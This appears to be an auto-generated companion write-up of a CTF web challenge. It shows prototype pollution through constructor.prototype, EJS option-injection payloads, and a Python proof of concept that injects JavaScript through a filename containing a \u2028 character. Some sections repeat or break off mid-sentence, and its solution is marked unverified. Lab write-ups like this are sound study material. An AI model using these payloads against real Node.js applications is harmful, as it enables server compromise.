# Ouroboros Report Builder — Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-14E578E687C03698`
> Repository: ushoxa/HI-Cyber-Con-2026-CTF
> Original path: Web/Ouroboros/Ouroboros.md
> Source: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Ouroboros/Ouroboros.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `prototype_pollution`
**Platform:** HI Cyber Con 2026 CTF
**Difficulty:** 

## Description

Ouroboros Report Builder is a small internal application that allows users to sign in, save branding configurations, and generate report previews. The application does not accept user-controlled templates or use eval(). However, its configuration system uses deep merging, and the report preview is generated using EJS. The objective is to exploit the report-rendering functionality to retrieve the flag stored on the server.

## Concept

Ouroboros Report Builder is a small internal application that allows users to sign in, save branding configurations, and generate report previews. The application does not accept user-controlled templates or use eval(). However, its configuration system uses deep merging, and the report preview is generated using EJS. The objective is to exploit the report-rendering functionality to retrieve the flag stored on the server.

## Objective

Reproduce the documented solution for Ouroboros Report Builder — Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Reconnaissance
- 1. Reconnaissance (command 2)
- 2. Discovering Prototype Pollution
- 2. Discovering Prototype Pollution (command 2)

## Tools

python, file

## Phases

### recon: 1. Reconnaissance

After opening the website, I discovered that authentication only required a username. The main application exposed two important endpoints: POST /api/report/config — Saves branding configuration. POST /api/report/preview — Renders the report using EJS. A normal preview request looked like this: The response contained a fixed HTML template: This suggested that the application was using a server-side template engine.

Documented artifact:
POST /api/report/preview
Content-Type: application/json

{
  "data": {
    "title": "Test",
    "body": "Test"
  }
}

### recon: 1. Reconnaissance (command 2)

After opening the website, I discovered that authentication only required a username. The main application exposed two important endpoints: POST /api/report/config — Saves branding configuration. POST /api/report/preview — Renders the report using EJS. A normal preview request looked like this: The response contained a fixed HTML template: This suggested that the application was using a server-side template engine.

Documented artifact:

  Test
  preview
  Test

### recon: 2. Discovering Prototype Pollution

The branding configuration accepted nested JSON objects that were deep-merged into the existing configuration. I tested the constructor.prototype property because it can sometimes bypass filters that specifically block proto. After saving the configuration and rendering the preview, the output changed: Instead of evaluating the EJS expressions, the application returned the template tags literally. This confirmed that the constructor.prototype path could influence the EJS renderer.

Documented artifact:
{
  "settings": {
    "constructor": {
      "prototype": {
        "delimiter": "?"
      }
    }
  }
}

**Expected:** output changed: Instead of evaluating the EJS expressions, the application returned the template tags literally.

### recon: 2. Discovering Prototype Pollution (command 2)

The branding configuration accepted nested JSON objects that were deep-merged into the existing configuration. I tested the constructor.prototype property because it can sometimes bypass filters that specifically block proto. After saving the configuration and rendering the preview, the output changed: Instead of evaluating the EJS expressions, the application returned the template tags literally. This confirmed that the constructor.prototype path could influence the EJS renderer.

Documented artifact:

**Expected:** output changed: Instead of evaluating the EJS expressions, the application returned the template tags literally.

### analysis: 3. Investigating EJS Options

I initially tested several EJS options associated with server-side template injection: However, these payloads did not execute JavaScript. Further testing showed that the renderer accepted certain options, including delimiter and strict, while the dangerous compilation options were not directly reachable through the same path. For example, passing "strict": true caused an EJS rendering error: This established that user-controlled preview data influenced EJS compilation, even though ordinary RCE

Documented artifact:
{
  "client": true,
  "escapeFunction": "1;return 'TEST';",
  "outputFunctionName": "test",
  "cache": false
}

**Expected:** title is not defined

### exploitation: 4. Alternative Attack Surface — Filename Injection

Instead of relying solely on prototype pollution, I investigated another EJS compilation option: filename. In certain EJS compilation paths, a supplied filename may be embedded in generated JavaScript as a sourceURL comment. The idea is to use a Unicode line-separator character (\u2028) to interfere with that generated comment and introduce JavaScript into the compiled function. A proof-of-concept payload was constructed as follows: It could then be supplied through the preview API: The intended

```python
marker = "OUROBOROS_TEST"

filename = (
    "report\u2028"
    "function escapeFn(x){"
    "return '" + marker + "';"
    "} //"
)
```

**Expected:** output.

### exploitation: 4. Alternative Attack Surface — Filename Injection (command 2)

Instead of relying solely on prototype pollution, I investigated another EJS compilation option: filename. In certain EJS compilation paths, a supplied filename may be embedded in generated JavaScript as a sourceURL comment. The idea is to use a Unicode line-separator character (\u2028) to interfere with that generated comment and introduce JavaScript into the compiled function. A proof-of-concept payload was constructed as follows: It could then be supplied through the preview API: The intended

```python
import requests

url = "https://TARGET/api/report/preview"

payload = {
    "data": {
        "title": "Test",
        "body": "Test",
        "filename": filename,
        "compileDebug": True,
        "client": False,
        "strict": False
    }
}

response = requests.post(url, json=payload)
print(response.text)
```

**Expected:** output.

### flag_recovery: 5. Flag

The objective was to obtain the flag from the server's filesystem. The original flag value was not preserved.*

**Expected:** <REDACTED_FLAG>

## Source

- Repository: `ushoxa/HI-Cyber-Con-2026-CTF`
- Path: `Web/Ouroboros/Ouroboros.md`
- Commit: `5a244e972dd80965ae1d786de3661c334351a04e`
- URL: https://github.com/ushoxa/HI-Cyber-Con-2026-CTF/blob/5a244e972dd80965ae1d786de3661c334351a04e/Web/Ouroboros/Ouroboros.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
